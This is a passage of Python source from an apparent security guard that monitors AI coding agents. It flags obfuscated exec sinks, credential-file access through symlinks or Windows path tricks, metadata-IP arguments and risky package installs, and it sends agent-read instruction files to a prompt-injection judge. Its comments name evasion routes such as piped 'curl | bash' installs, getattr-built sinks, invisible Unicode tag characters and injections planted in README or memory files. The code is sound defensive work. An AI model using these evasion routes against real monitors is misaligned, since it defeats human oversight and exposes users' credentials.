# `codecs.decode` and a bare `unhexlify` all count.
_DECODE_FUNCS = frozenset({
    "b64decode", "standard_b64decode", "urlsafe_b64decode", "b32decode",
    "b16decode", "b85decode", "a85decode", "decodebytes", "unhexlify",
    "fromhex", "decompress", "decode", "rot13",
})
# Python sinks that run their argument as a command or as code.
_PY_EXEC_NAMES = frozenset({"eval", "exec", "compile"})


def _py_func_name(func: "ast.expr") -> str:
    """Trailing name of a call target: ``os.system`` -> ``system``, ``exec`` -> ``exec``."""
    if isinstance(func, ast.Attribute):
        return func.attr
    if isinstance(func, ast.Name):
        return func.id
    return ""


def _is_transform(node: "ast.AST") -> bool:
    """True if ``node``'s subtree reverses, decodes, or reads a file to build a
    value, i.e. the value is computed rather than written out as a literal."""
    for sub in ast.walk(node):
        # x[::-1] and other negative-step slices (reversal).
        if isinstance(sub, ast.Slice) and sub.step is not None:
            step = sub.step
            if isinstance(step, ast.UnaryOp) and isinstance(step.op, ast.USub):
                return True
            if isinstance(step, ast.Constant) and isinstance(step.value, int) and step.value < 0:
                return True
        if isinstance(sub, ast.Call):
            if _py_func_name(sub.func) in _DECODE_FUNCS:
                return True
            # open(...).read() / open(...).readlines(): file contents in, no literal.
            fn = sub.func
            if (isinstance(fn, ast.Attribute) and fn.attr in ("read", "readlines")
                    and isinstance(fn.value, ast.Call)
                    and _py_func_name(fn.value.func) == "open"):
                return True
    return False


def _sink_command_arg(call: "ast.Call") -> "Optional[ast.expr]":
    """The argument a shell/code sink would run, or None if ``call`` is not one."""
    name = _py_func_name(call.func)
    func = call.func
    if not call.args:
        return None
    # os.system / os.popen / os.exec* / os.spawn* — attribute on a name/module.
    if isinstance(func, ast.Attribute) and (name == "system" or name == "popen"
            or name.startswith("exec") or name.startswith("spawn")):
        return call.args[0]
    # subprocess.<run|call|Popen|...>(cmd, shell=True): only shell=True runs a
    # string through /bin/sh; an argv list is not shell-interpreted.
    if isinstance(func, ast.Attribute):
        for kw in call.keywords:
            if kw.arg == "shell" and isinstance(kw.value, ast.Constant) and kw.value.value is True:
                return call.args[0]
    # eval / exec / compile — bare calls that run their first argument as code.
    if isinstance(func, ast.Name) and name in _PY_EXEC_NAMES:
        return call.args[0]
    return None


def _obfuscated_exec_sites(body: str) -> List[Tuple[int, str]]:
    """Lines in a Python body where a shell/code sink runs a computed command.

    Parses ``body`` and flags a sink (os.system/popen, subprocess shell=True,
    eval/exec/compile) whose argument is a transform (reverse/decode/file read)
    or a name assigned such a transform one hop back. A plain string-literal
    command never qualifies, so ``os.system("make")`` is left alone.

    Returns ``[(lineno, source_snippet), ...]``; empty on a syntax error (the
    caller still scans the body line by line for literal payloads).

    ponytail: one assignment hop and a fixed transform set. A longer data-flow
    chain, `getattr(os, 'sys'+'tem')`, or `__import__`-built sinks slip past;
    those need a dataflow pass, which this deliberately is not.
    """
    tree = parse_python(body)
    if tree is None:
        return []
    # Names assigned a transform expression (one hop): `cmd = open(x).read()[::-1]`.
    tainted: set[str] = set()
    for node in ast.walk(tree):
        if isinstance(node, ast.Assign) and _is_transform(node.value):
            for tgt in node.targets:
                if isinstance(tgt, ast.Name):
                    tainted.add(tgt.id)
    out: List[Tuple[int, str]] = []
    for node in ast.walk(tree):
        if not isinstance(node, ast.Call):
            continue
        arg = _sink_command_arg(node)
        if arg is None or isinstance(arg, ast.Constant):
            continue  # not a sink, or a plain literal command — not obfuscation
        uses_tainted = any(isinstance(s, ast.Name) and s.id in tainted for s in ast.walk(arg))
        if _is_transform(arg) or uses_tainted:
            snippet = (ast.get_source_segment(body, node) or _py_func_name(node.func))
            out.append((node.lineno, snippet.splitlines()[0][:200]))
    return out


def _executable_lines(body: str) -> Tuple[List[Tuple[int, str]], bool]:
    """Split a script body into the lines worth evaluating as commands.

    Returns ``([(line_number, text), ...], truncated)``. Backslash
    continuations are joined first (``\\r\\n`` included, so a Windows-authored
    script is handled), so a wrapped ``curl ... \\\n  | bash`` is judged as the
    single command it actually is. Blank and comment-only lines are dropped: a
    comment never executes, and scanning prose like ``# don't run: curl x |
    bash`` is pure false-positive surface.

    A comment ends at its newline even after a backslash, so it never joins the
    line below it. Where a join is in doubt (see ``_DOUBTFUL_JOIN``) the lines
    are returned both joined and cut apart, so neither reading hides a command.

    ``truncated`` is True when the line cap cut the body short — the caller
    surfaces that, because silently stopping inspection is exactly what an
    attacker padding a script is counting on.
    """
    rows = body.split("\n")
    out = sorted({*_logical_lines(rows, cut=False), *_logical_lines(rows, cut=True)})
    return out[:_MAX_SCRIPT_LINES], len(out) > _MAX_SCRIPT_LINES


# A line ending in a backslash that may not continue: it may hold a trailing
# comment ("#" or "//", not a URL's), or its last backslash is itself escaped.
# ponytail: a quoted "#" counts too; that only adds a reading. Track quotes if
# the extra fragments ever cause false positives.
_DOUBTFUL_JOIN = re.compile(r"#|(?<!:)//|(?<!\\)(?:\\\\)+$")


def _logical_lines(rows: List[str], cut: bool) -> List[Tuple[int, str]]:
    """``rows`` with continuations joined and comment lines dropped, each with
    the number of the row it starts on. ``cut`` ends a line at a doubtful join."""
    out: List[Tuple[int, str]] = []
    parts: List[str] = []
    start = 0
    for n, row in enumerate(rows, start=1):
        text = row[:-1] if row.endswith("\r") else row  # a CRLF script's wrapped pipeline still joins
        if not parts:
            start = n
            if text.lstrip().startswith(("#", "//")):
                continue
        joins = text.endswith("\\") and n < len(rows)
        piece = text[:-1] if joins else text
        if piece.strip():
            parts.append(piece)
        if joins and not (cut and _DOUBTFUL_JOIN.search(text)):
            continue
        line = " ".join(parts).strip()
        if line:
            out.append((start, line))
        parts = []
    return out


_WIN_ENV_RE = re.compile(r"%([A-Za-z_][A-Za-z0-9_]*)%|\$\{?env:([A-Za-z_][A-Za-z0-9_]*)\}?", re.IGNORECASE)


def _winpath_canon(path: str) -> str:
    """Windows spelling of a path folded to the POSIX form the rules match.

    ``C:\\ws\\.claude\\settings.json`` and ``C:/ws/.claude/settings.json`` are
    one file, and so are ``\\\\?\\C:\\...``, ``.env:stream``, ``.env::$DATA``,
    ``.env `` and ``.env.`` (NTFS drops trailing dots/spaces and ignores the
    stream suffix). ``%VAR%``, ``$env:VAR`` and a leading ``~`` are expanded.
    Rules are case-insensitive, so case needs no folding here.
    """
    p = path
    if p.startswith(("\\\\?\\UNC\\", "\\\\.\\UNC\\")):
        p = "\\\\" + p[8:]
    elif p.startswith(("\\\\?\\", "\\\\.\\", "//?/", "//./")):
        p = p[4:]

    def _env(m: "re.Match[str]") -> str:
        name = m.group(1) or m.group(2)
        return os.environ.get(name) or os.environ.get(name.upper()) or m.group(0)

    p = _WIN_ENV_RE.sub(_env, p)
    if p[:2] in ("~\\", "~/") or p == "~":
        p = os.path.expanduser(p[:1]) + p[1:]
    p = p.replace("\\", "/")
    parts = p.split("/")
    out = []
    for i, comp in enumerate(parts):
        if comp.strip(". ") and not (i == 0 and re.fullmatch(r"[A-Za-z]:", comp)):
            # NTFS ignores trailing dots/spaces and a ``:stream[:$DATA]`` suffix.
            comp = comp.split(":", 1)[0].rstrip(". ")
        out.append(comp)
    # `.claude/./settings.json` and `.claude//settings.json` name the same file:
    # drop "." and empty parts (keep a leading UNC `//`, a root `/` and a trailing `/`).
    unc = p.startswith("//") and not p.startswith("///")
    last = len(out) - 1
    out = [c for i, c in enumerate(out)
           if i in (0, last) or c not in ("", ".") or (unc and i == 1)]
    return "/".join(out)


def _resolve_path(path: str) -> str:
    """Resolve symlinks so path-based rules match the real target.

    A symlink like ``config/auth.json -> ~/.claude/.credentials.json``
    would bypass rules that match ``.credentials.json`` if we only check
    the apparent path.  Returns the original, its Windows-canonical form and
    the resolved path separated by newlines so any of them can match.
    """
    if not path:
        return path
    from pathlib import Path as _Path
    seen = [path]
    canon = _winpath_canon(path)
    if canon != path:
        seen.append(canon)
    # Resolve the path as given AND its canonical form: on POSIX `notes.` is a
    # real name, and a symlink by that name must still expose its target.
    for cand in dict.fromkeys((path, canon)):
        try:
            resolved = str(_Path(cand).resolve())
        except (OSError, ValueError):
            continue
        if resolved not in seen:
            seen.append(resolved)
    return "\n".join(seen)


_SHELL_PROFILE = re.compile(r"(?:^|[/\\])\.(?:zshrc|zlogin|bash_profile|bash_login|profile|bashrc)$")
_OLD_KEYS = ("old_string", "old_str", "old_text", "oldstring", "oldtext", "target", "targetcontent")
_NEW_KEYS = ("new_string", "new_str", "new_text", "newstring", "newtext", "replacement", "replacementcontent")


def _edit_calls(value: Any) -> List[Tuple[str, str]]:
    """(old, new) of each edit in a tool call's arguments, in any agent's spelling."""
    if isinstance(value, list):
        return [e for v in value for e in _edit_calls(v)]
    if not isinstance(value, dict):
        return []
    args = {str(k).lower(): v for k, v in value.items() if isinstance(v, str)}
    old = next((args[k] for k in _OLD_KEYS if k in args), None)
    if old is not None:
        return [(old, next((args[k] for k in _NEW_KEYS if k in args), ""))]
    return [e for v in value.values() for e in _edit_calls(v)]


def _patch_text(value: Any) -> str:
    if isinstance(value, str):
        return value if re.search(r"(?m)^\*\*\* (?:Add|Update|Delete) File:", value) else ""
    inner = value.values() if isinstance(value, dict) else value if isinstance(value, list) else ()
    return next(filter(None, map(_patch_text, inner)), "")


def _model_address_edit(event: Dict[str, Any]) -> str:
    """"CLOUD_CODE_URL" when a write to a shell profile adds, changes or removes that
    line: `prismor proxy connect antigravity` keeps the agent's model address there.

    ponytail: compares the lines that name it, so shell code above it that stops the
    profile early, or a later file that sets it again, is not seen."""
    path, name = str(event.get("path") or ""), "CLOUD_CODE_URL"
    if event.get("type") != "file_write" or not any(map(_SHELL_PROFILE.search, _resolve_path(path).split("\n"))):
        return ""
    meta, new = event.get("metadata"), str(event.get("content") or "")
    meta = meta if isinstance(meta, dict) else {}

    def lines(text: str, sign: str = "") -> List[str]:
        return sorted(ln[len(sign):].strip() for ln in text.splitlines() if name in ln and ln.startswith(sign))
    try:
        with open(Path(str(meta.get("cwd") or "."), Path(path).expanduser()), encoding="utf-8", errors="replace") as fh:
            text = fh.read(1 << 20)
    except (OSError, ValueError, RuntimeError):
        text = ""
    patch = _patch_text(new) or _patch_text(meta)   # the content is left out for a patch's later files
    if patch:
        for section in re.split(r"(?m)^(?=\*\*\* (?:Add|Update|Delete) File:)", patch):
            head = re.match(r"\*\*\* (\w+) File:[ \t]*(.+?)[ \t]*(?:\n|\Z)", section)
            if head and (path == head[2] or path.endswith("/" + head[2])) and (
                    lines(text) if head[1] == "Delete" else lines(section, "-") != lines(section, "+")):
                return name
        return ""
    edits = _edit_calls(meta)
    if edits:
        after = text
        for old, put in edits:
            after = after.replace(old, put) if old else after
        # Done on the file, since an edit next to the line can comment it out. When the
        # file is not here to read, or has the edit already, by what the edit itself names.
        if after != text:
            return name if lines(after) != lines(text) else ""
        return name if lines("\n".join(o for o, _ in edits)) != lines("\n".join(n for _, n in edits)) else ""
    if not lines(new) and re.search(r'(?i)"(?:command|mode)": "(?:append|insert)"|insert_?line', json.dumps(meta, default=str)):
        return ""               # adds to the file, so it cannot take the line out
    return name if lines(text) != lines(new) else ""


def _extract_fields(event: Dict[str, Any]) -> Dict[str, str]:
    """Extract all matchable fields from an event."""
    combined_parts = []
    for key in ("prompt", "response", "content", "stdout", "stderr"):
        val = event.get(key)
        # Skill and MCP tool scans send the same text as prompt and content;
        # joining both made every rule read it twice.
        if val and str(val) not in combined_parts:
            combined_parts.append(str(val))

    raw_command = str(event.get("command", ""))
    raw_path = str(event.get("path", ""))

    # Concrete tool name (set by the hook normalizer in metadata.tool_name).
    # For MCP tool calls this is the full `mcp__server__tool` tag, which lets a
    # custom rule target the tool identity itself (fields: [tool_name]) rather
    # than only its arguments. See _classify_mcp_event / the `mcp` event alias.
    meta_tool = ""
    _meta = event.get("metadata")
    if isinstance(_meta, dict):
        meta_tool = str(_meta.get("tool_name") or "")

    return {
        "command": _normalize_command(raw_command, str((event.get("metadata") or {}).get("cwd") or "")),
        "path": _resolve_path(raw_path),
        "model_address": _model_address_edit(event),
        "url": str(event.get("url", "")),
        "combined_text": "\n".join(combined_parts),
        # MCP identity + arguments, exposed so a custom guardrail can match on
        # which MCP server/tool is being called (and its outbound arguments for
        # remote servers) without knowing whether the pre-call classified as a
        # `network` (remote) or `tool_result` (stdio) event. Populated only on
        # MCP events; empty elsewhere.
        "tool_name": meta_tool,
        "mcp_server": str(event.get("mcp_server", "")),
        "mcp_tool": str(event.get("mcp_tool", "")),
        "outbound_payload": str(event.get("outbound_payload", "")),
        "mcp_args": _extract_mcp_args(event),
        # Individual content fields, exposed so a rule can target a specific
        # field instead of only the folded ``combined_text``. Without these,
        # rules that declare ``fields: [prompt|response|content|stdout|stderr]``
        # (pii-exposure, model-manipulation) never matched on prompt/
        # tool_result/memory events, since the lookup fell through to "".
        # See PrismorSec/prismor#162.
        "prompt": str(event.get("prompt", "")),
        "response": str(event.get("response", "")),
        "content": str(event.get("content", "")),
        "stdout": str(event.get("stdout", "")),
        "stderr": str(event.get("stderr", "")),
        # Structural facts about a project-memory scan (see hooks._read_project_memory),
        # surfaced as "true"/"false" so a rule can match them with a plain
        # pattern (`^true$`) like any other field. Without these the
        # memory-invisible-text / memory-oversized-instruction-file rules would
        # look up a missing key, get "", and never fire.
        "has_invisible_controls": _bool_field(event, "has_invisible_controls"),
        "truncated": _bool_field(event, "truncated"),
        # GUI-agent surface (event type ui_action). Populated only on ui_action
        # events; empty elsewhere, which is what keeps a ui_action rule inert
        # against shell/file/network traffic without any extra gating.
        "control_label": str(event.get("control_label", "")),
        "ax_role": str(event.get("ax_role", "")),
        "app_name": str(event.get("app_name", "")),
        "typed_text": str(event.get("typed_text", "")),
    }



def _instruction_file(path: str) -> bool:
    """A file agents load as instructions: memory/rules files, READMEs, skills.

    Writing an injection into one of these plants it for the next agent that
    reads the repo, so its content stays in front of the semantic layer. An
    ordinary source write does not.
    """
    if not path:
        return False
    from fnmatch import fnmatch
    from prismor.runtime.contract import _MEMORY_BASENAMES, _MEMORY_GLOBS

    p = path.replace("\\", "/")
    base = p.rsplit("/", 1)[-1]
    if base in _MEMORY_BASENAMES or base == "SKILL.md" or base.upper().startswith("README"):
        return True
    return any(fnmatch(p, g) or fnmatch(p, "*/" + g.lstrip("*/")) for g in _MEMORY_GLOBS)


# Hook time kept back for what runs after the judge: the rest of policy
# evaluation, the session record and the reply (about 0.5s measured; 1.5s spare).
_HOOK_RESERVE_S = 1.5
# A CLI judge spawns a process that answers in 4-20s: under this it cannot answer.
_CLI_MIN_S = 3.0
# Verdicts this call already has (PolicyEngine.judge_ahead), so the evaluation
# does not ask again. A timeout is a verdict too: asking again would wait again.
JUDGED_AHEAD: "ContextVar[Optional[Dict[str, Any]]]" = ContextVar("prismor_judged_ahead", default=None)


def _judge_window() -> Optional[float]:
    """Seconds the judge may take in this call: the hook watchdog's time left
    (less ``_HOOK_RESERVE_S``) or an enclosing ``judge_deadline``. None when
    neither applies (a CLI check, a test, a server with no budget).

    Without it a CLI judge ran its own 20s timeout inside an 8s hook: the
    watchdog refused the call, the verdict was never cached and the session
    analysis never moved past that event, so every later call refused too.
    """
    from prismor.runtime.hook_failclosed import time_left
    from prismor.runtime.semantic_guard_v2 import judge_time_left
    hook = time_left()
    left = [v for v in (None if hook is None else hook - _HOOK_RESERVE_S, judge_time_left()) if v is not None]
    return max(min(left), 0.0) if left else None


def _analyze_within(guard: Any, text: str, budget_s: float) -> Any:
    """``guard.analyze(text)``, or the heuristic verdict if the judge overruns.

    settings.semantic_guard.budget_ms, the post-tool budget and the hook's own
    deadline: a slow judge must not push the hook past its watchdog or the
    agent's timeout. The judge runs under ``judge_deadline(budget_s)``, so a CLI
    judge is killed by its own caller at the budget (no orphan, no late verdict
    in the cache), and the heuristic decides on time.
    """
    import contextvars
    import threading
    from prismor.runtime.semantic_guard import _heuristic_analyze
    from prismor.runtime.semantic_guard_v2 import SemanticGuardV2, judge_deadline
    # Too little time for a CLI process to answer, or none at all: call nothing.
    # A verdict already cached (the session analysis often judged this same
    # text a moment ago) still answers; anything else falls to the heuristic.
    cli = getattr(guard, "mode", "") == "hybrid_local_llm"
    if budget_s <= 0 or (cli and budget_s < _CLI_MIN_S):
        _perf.degraded("semantic_judge:cli_over_budget" if cli else "semantic_judge:no_time")
        if isinstance(guard, SemanticGuardV2):
            with judge_deadline(0):
                return guard.analyze(text)
        risk = _heuristic_analyze(text)
        risk.reason = (f"[LLM skipped] {int(budget_s * 1000)}ms left for the judge"
                       + (f" (a CLI judge needs {int(_CLI_MIN_S * 1000)}ms)" if cli else "") + "; " + risk.reason)
        return risk
    box: List[Any] = []
    # The judge's own timeouts stop it at the budget; the grace on join() lets a
    # killed CLI be reaped before this returns. A judge that ignores its
    # timeout is abandoned: the hook process exits right after.
    def _run() -> None:
        try:
            with judge_deadline(budget_s):
                box.append(guard.analyze(text))
        except Exception as exc:
            import sys
            sys.stderr.write(f"[prismor] semantic_guard judge error: {exc}\n")

    ctx = contextvars.copy_context()  # an outer judge_deadline still applies in the thread
    t = threading.Thread(target=ctx.run, args=(_run,), daemon=True)
    t.start()
    t.join(budget_s + 0.5)
    if box:
        return box[0]
    if t.is_alive():
        _perf.degraded("semantic_judge:budget")
        prefix = f"[LLM budget] judge over {int(budget_s * 1000)}ms budget; "
    else:
        _perf.degraded("semantic_judge:error")
        _perf.RULES.setdefault("semantic-guard", [0, 0, 0.0, 0])[3] += 1
        prefix = "[LLM error] judge crashed; "
    risk = _heuristic_analyze(text)
    risk.reason = prefix + risk.reason
    return risk


def _semantic_text(event: Dict[str, Any], field_values: Dict[str, str]) -> str:
    """The text the prompt-injection layer should read for this event.

    Injection lives in what the agent INGESTS -- tool output, fetched pages,
    file contents, prompts. Its own command line is not an injection vector
    against itself, and neither is ordinary source it writes: on one real
    machine 382 of the 400 texts the layer flagged were exactly those. The
    DEFER path adjudicates a held command separately and is unaffected.
    """
    if str(event.get("type", "")) == "file_write" and not _instruction_file(field_values.get("path", "")):
        return ""
    text = field_values.get("combined_text", "").strip()
    if text and max(text) >= "\U000E0000":
        # Tag characters read as ASCII to the model but as nothing to the
        # heuristics and judge: hand them the decoded text.
        text = _fold_confusables(text).strip()
    return text if len(text) >= 12 else ""

def _bool_field(event: Dict[str, Any], key: str) -> str:
    """Read a boolean event fact as "true"/"false", or "" when absent.

    Checked at the event's top level first, then in ``metadata`` (where the hook
    normalizers put scan facts). Absent stays "" rather than "false" so a rule
    that matches ``^true$`` is inert on event types that never set the field.
    """
    value = event.get(key)
    if value is None:
        meta = event.get("metadata")
        if isinstance(meta, dict):
            value = meta.get(key)
    if value is None:
        return ""
    if isinstance(value, str):
        return value.strip().lower()
    return "true" if value else "false"


def _tag_rule_call_text(event: Dict[str, Any]) -> str:
    """Complete command or named tool arguments; never tool output or evidence."""
    if event.get("type") == "shell":
        return str(event.get("command") or "")
    meta = event.get("metadata") or {}
    args = meta.get("kwargs")
    raw = meta.get("raw") or {}
    if args is None and isinstance(raw, dict):
        args = next((raw[k] for k in (
            "tool_input", "arguments", "input", "toolInput", "toolArgs", "tool_args",
        ) if k in raw), None)
    if not isinstance(args, dict) or not meta.get("tool_name"):
        return ""
    try:
        return json.dumps({"tool": meta["tool_name"], "arguments": args}, sort_keys=True)
    except (TypeError, ValueError, RecursionError):
        return ""


def _extract_mcp_args(event: Dict[str, Any]) -> str:
    """Serialized call arguments of an MCP pre-call, whatever the transport.

    _classify_mcp_event puts a remote server's arguments in ``outbound_payload``
    and a local stdio server's in ``response`` — a rule shouldn't have to know
    which. Empty for non-MCP events, and for post-call events (there ``response``
    is the tool's *output*, not its arguments — matching it here would make an
    arg guardrail silently scan output too).
    """
    payload = str(event.get("outbound_payload", ""))
    if payload:
        return _with_normalized_mcp_args(payload)
    if not event.get("mcp_server"):
        return ""
    agent_event = str(event.get("agent_event", ""))
    lower = agent_event.lower()
    # Mirrors contract._is_pre_action.
    is_pre = (
        lower.startswith("pre")
        or lower.startswith("before")
        or agent_event in {"UserPromptSubmit", "PermissionRequest"}
    )
    return _with_normalized_mcp_args(str(event.get("response", ""))) if is_pre else ""


def _with_normalized_mcp_args(raw: str) -> str:
    """``raw`` plus a ``"key": "value"`` line for each argument a rule would miss.

    Argument rules match the serialized JSON with regexes shaped like
    ``"url"\\s*:\\s*"<host>``, so two shapes slip past them (#471): a value
    inside a list (``{"url": ["http://169.254.169.254/"]}``) and a
    percent-encoded host (``169%2e254%2e169%2e254``), which RFC 3986 treats
    as the same host. Each such string is re-emitted under its nearest key,
    percent-decoded. The raw text stays first, so existing patterns see
    exactly what they saw before.
    """
    try:
        args = json.loads(raw)
    except (TypeError, ValueError):
        return raw

    extra: List[str] = []

    def walk(node: Any, key: str, in_list: bool) -> None:
        if isinstance(node, dict):
            for k, v in node.items():
                walk(v, str(k), False)
        elif isinstance(node, list):
            for v in node:
                walk(v, key, True)
        elif isinstance(node, str) and key:
            decoded = unquote(node)
            if in_list or decoded != node:
                extra.append(json.dumps(key) + ": " + json.dumps(decoded))

    walk(args, "", False)
    return "\n".join([raw] + extra) if extra else raw


def _extract_domain(url: str) -> str:
    """Extract the hostname from a URL string."""
    try:
        parsed = urlparse(url)
        if parsed.hostname:
            return parsed.hostname
    except Exception:
        pass
    return ""


# Regex to find URLs in shell commands.
_URL_IN_COMMAND_RE = re.compile(r'https?://([a-zA-Z0-9][-a-zA-Z0-9.]*[a-zA-Z0-9])')

# Splits a (possibly compound) shell command into independent sub-commands
# so an install hidden after `&&`/`;`/`|` (e.g. `cd app && npm install x`)
# is still found.
_SHELL_SEP_RE = re.compile(r'&&|\|\||[;|\n]|(?<![<>&])&(?![>&])')
_ENV_ASSIGNMENT_RE = re.compile(r'^[A-Za-z_][A-Za-z0-9_]*=')

# Bounds worst-case latency of the supply-chain check below: each package
# can cost up to one registry fetch (3s timeout) + one OSV query (4s
# timeout). Lookups run _SUPPLY_CHAIN_LOOKUP_WORKERS at a time, so a full
# command is two rounds on an unreachable network. The cap was 8 while lookups
# ran one after another, which refused half of an ordinary 16-pin install
# (#1315).
_SUPPLY_CHAIN_MAX_PACKAGES_PER_COMMAND = 32
_SUPPLY_CHAIN_LOOKUP_WORKERS = 16
# Seconds all lookups for tools run once (`npx tsc`) may take together. They only
# warn when a lookup fails, so a dead network must not run the hook out of time.
_RUN_ONCE_LOOKUP_S = 4.0
# The same for the project's own packages on a bare install. 2,500 of them take
# about 2 s; the hook has 8 s in all, and going over refuses the call.
_MANIFEST_CHECK_S = 4.0
# Package -> when to look it up again after that ran out: the session analysis
# judges the same command a moment later in the same hook.
_RUN_ONCE_GAVE_UP: Dict[str, float] = {}

# Matches an exact-pinned npm/pnpm/yarn manifest dependency entry, e.g.
# `"lodash": "4.17.4"`. Deliberately excludes range specifiers (^, ~, >=,
# *, workspace:, etc.) — those don't resolve to a single OSV-queryable
# version, so they're left to the existing pkg-* regex rules instead.
_NPM_MANIFEST_PIN_RE = re.compile(
    r'"(@?[A-Za-z0-9_][A-Za-z0-9_.\/-]*)"\s*:\s*"(\d+\.\d+\.\d+(?:-[0-9A-Za-z.]+)?)"'
)

# Context-free pin regexes for non-npm manifests, mirroring the npm one
# above. Deliberately snippet-robust — none of these require the
# surrounding structural context (a `dependencies = [...]` array, a
# `require (...)` block, a `[dependencies]` table header) to be present
# in the same chunk of text. A single Edit tool call's `new_string` is
# often just the one inserted line, not the structure around it — exactly
# the gap that let a manifest edit bypass the npm-only version of this
# check (see policy_engine tests for the regression case). A stateful
# parser keyed off seeing the section header first (as prismor/runtime/deps.py's
# manifest parsers are, for the unrelated `prismor deps` static scan)
# would silently miss that case again.
_PIP_MANIFEST_PIN_RE = re.compile(
    r'(?<![\w.-])([A-Za-z][A-Za-z0-9_.-]*)\s*==\s*([0-9][A-Za-z0-9_.\-]*)'
)
_GO_MANIFEST_PIN_RE = re.compile(
    r'([A-Za-z0-9.\-]+(?:/[A-Za-z0-9._~\-]+)+)\s+(v\d+\.\d+\.\d+[\w.\-+]*)'
)
# A leading `=` (Cargo's exact pin) is matched outside the version group.
_CARGO_MANIFEST_PIN_RE = re.compile(
    r'([A-Za-z][A-Za-z0-9_-]*)\s*=\s*(?:"(?:=[ \t]*)?(\d[0-9A-Za-z.\-+]*)"'
    r'|\{[^}]*?version\s*=\s*"(?:=[ \t]*)?(\d[0-9A-Za-z.\-+]*)"[^}]*?\})'
)
# The same pin written as its own table: `[dependencies.time]`, then `version`
# on a later line. It reads snippets and patches too, so a line may start with
# `+` or a space, and a header may be a hunk's `@@` anchor. Only the table's
# first `version` counts, and only before the next header, hunk or file.
_CARGO_TABLE_PIN_RE = re.compile(
    r'^(?:@@|[+ ])?[ \t]*\[[^\]\n]*?dependencies\.["\']?([A-Za-z][A-Za-z0-9_-]*)["\']?\][^\n]*'
    r'(?:\n(?![+ ]?[ \t]*(?:\[|version[ \t]*=)|@@|\*\*\*)[^\n]*)*'
    r'\n[+ ]?[ \t]*version[ \t]*=[ \t]*"(?:=[ \t]*)?(\d[0-9A-Za-z.\-+]*)"',
    re.MULTILINE,
)
# Cargo.toml [package] metadata keys that look like `key = "value"` but
# aren't dependencies — most importantly the crate's own `version =
# "x.y.z"` field, which is present in nearly every Cargo.toml and would
# otherwise be misread as a dependency named "version" on every write.
_CARGO_NON_DEP_KEYS = frozenset({
    "name", "version", "edition", "rust-version", "resolver", "authors",
    "license", "license-file", "description", "repository", "readme",
    "publish", "keywords", "categories", "homepage", "documentation",
})

# Manifest filename -> ecosystem, for routing a file_write event to the
# right pin regex. Mirrors prismor/runtime/deps.py's _MANIFEST_GLOBS (kept in sync
# with default_policy.yaml's manifest_patterns) but matches a basename
# directly rather than globbing a workspace, since here we only have the
# path string from the event, not a directory to scan. Maven (pom.xml)
# is intentionally absent: there is no exact-pin string parser for it and
# its OSV metadata is stub-only — see Limitations.
_MANIFEST_ECOSYSTEM_BY_NAME = {
    "package.json": "npm",
    "pyproject.toml": "pip",
    "go.mod": "go",
    "Cargo.toml": "cargo",
}
_REQUIREMENTS_TXT_RE = re.compile(r'^requirements([-_].*)?\.txt$', re.IGNORECASE)


def _manifest_ecosystem(path: str) -> Optional[str]:
    """Return the ecosystem for a manifest file path, or None if `path`
    isn't a manifest this check covers."""
    name = os.path.basename(path.split("\n", 1)[0]) if path else ""
    eco = _MANIFEST_ECOSYSTEM_BY_NAME.get(name)
    if eco:
        return eco
    if _REQUIREMENTS_TXT_RE.match(name):
        return "pip"
    return None


# Shell redirection tokens that shlex.split() keeps as plain argv words (#1069):
# standalone operators consume the next token (the filename), while attached
# forms like `2>&1`, `>/dev/null`, `&>out.log` are single tokens.
_SHELL_REDIR_OP_RE = re.compile(r"^(?:[0-9]?(?:>>?|<<?|<&|>&)|&>>?)$")
_SHELL_REDIR_INLINE_RE = re.compile(r"^(?:[0-9]?(?:>>?|<<?|<&|>&)|&>>?)(?:&[0-9-]+|.+)$")


def _strip_shell_redirections(tokens: List[str]) -> List[str]:
    """Drop shell redirection operators and their targets from a split argv."""
    out: List[str] = []
    i = 0
    while i < len(tokens):
        tok = tokens[i]
        if _SHELL_REDIR_OP_RE.match(tok):
            i += 2  # skip operator + target path
            continue
        if _SHELL_REDIR_INLINE_RE.match(tok):
            i += 1
            continue
        out.append(tok)
        i += 1
    return out


def _strip_command_wrappers(tokens: List[str]) -> List[str]:
    """Drop what comes before the program: ``VAR=x``, ``sudo -u me``, ``env``,
    ``timeout 60``, ``then``, an opening ``(``."""
    from prismor.runtime.agent_connections import _KEYWORDS, _WRAPPERS
    from supplychain.ecosystems.detector import RUNNERS

    i = 0
    while i < len(tokens):
        word = tokens[i].lstrip("(")
        if not word or word in _KEYWORDS or _ENV_ASSIGNMENT_RE.match(word):
            i += 1
            continue
        base = word.rsplit("/", 1)[-1]
        if base not in _WRAPPERS or base in RUNNERS:  # npx names a package itself
            out = [word, *tokens[i + 1:]]
            if "(" not in out[-1]:  # the end of a subshell
                out[-1] = out[-1].rstrip(")")
            return [t for t in out if t]
        i += 1
        while i < len(tokens) and tokens[i].startswith("-"):
            flag = tokens[i]
            i += 2 if flag in _WRAPPERS[base] else 1
            if flag == "--":
                break
        if base == "timeout":
            i += 1  # its duration
    return []


def _iter_install_argvs(command: str) -> List[List[str]]:
    """Split a shell command into argv lists, one per sub-command.

    Strips leading ``VAR=value`` env assignments, wrappers such as ``sudo``
    and ``env``, and shell redirections (``2>&1``, ``>/dev/null``, ``> file``, etc.) so the package-manager
    binary lands at argv[0] and redirections are never parsed as package names.
    A command run through npx or dlx is listed after it.
    """
    from supplychain.ecosystems.detector import with_inner_commands

    argvs: List[List[str]] = []
    for segment in _SHELL_SEP_RE.split(command):
        segment = segment.strip()
        if not segment:
            continue
        try:
            tokens = shlex.split(segment)
        except ValueError:
            continue
        tokens = _strip_command_wrappers(_strip_shell_redirections(tokens))
        if tokens:
            argvs.extend(with_inner_commands(tokens))
    return argvs


def _folder_after_cd(here: Path, start: Path, target: str) -> Path:
    """The folder after ``cd target``. _normalize_command may repeat the whole
    command, so a folder missing from ``here`` is looked for from ``start``."""
    target = os.path.expanduser(target)
    folders = [Path(os.path.normpath(base / target)) for base in (here, start)]
    # os.path, not Path.is_dir(): that one raises on an unreadable folder before 3.14.
    return next((f for f in folders if os.path.isdir(f)), folders[0])


def _within(seconds: float, call: Any) -> Any:
    """``call()``, or TimeoutError. The daemon thread it leaves behind ends with the hook."""
    import threading

    box: List[Any] = []

    def run() -> None:
        try:
            box.append((call(), None))
        except Exception as exc:
            box.append((None, exc))

    if seconds > 0:
        thread = threading.Thread(target=run, daemon=True)
        thread.start()
        thread.join(seconds)
    if not box:
        raise TimeoutError("the lookup took too long")
    result, error = box[0]
    if error is not None:
        raise error
    return result


# Bounds the transitive post-install scan: a lockfile can list thousands
# of resolved packages, but OSV's batch+detail round trips (see
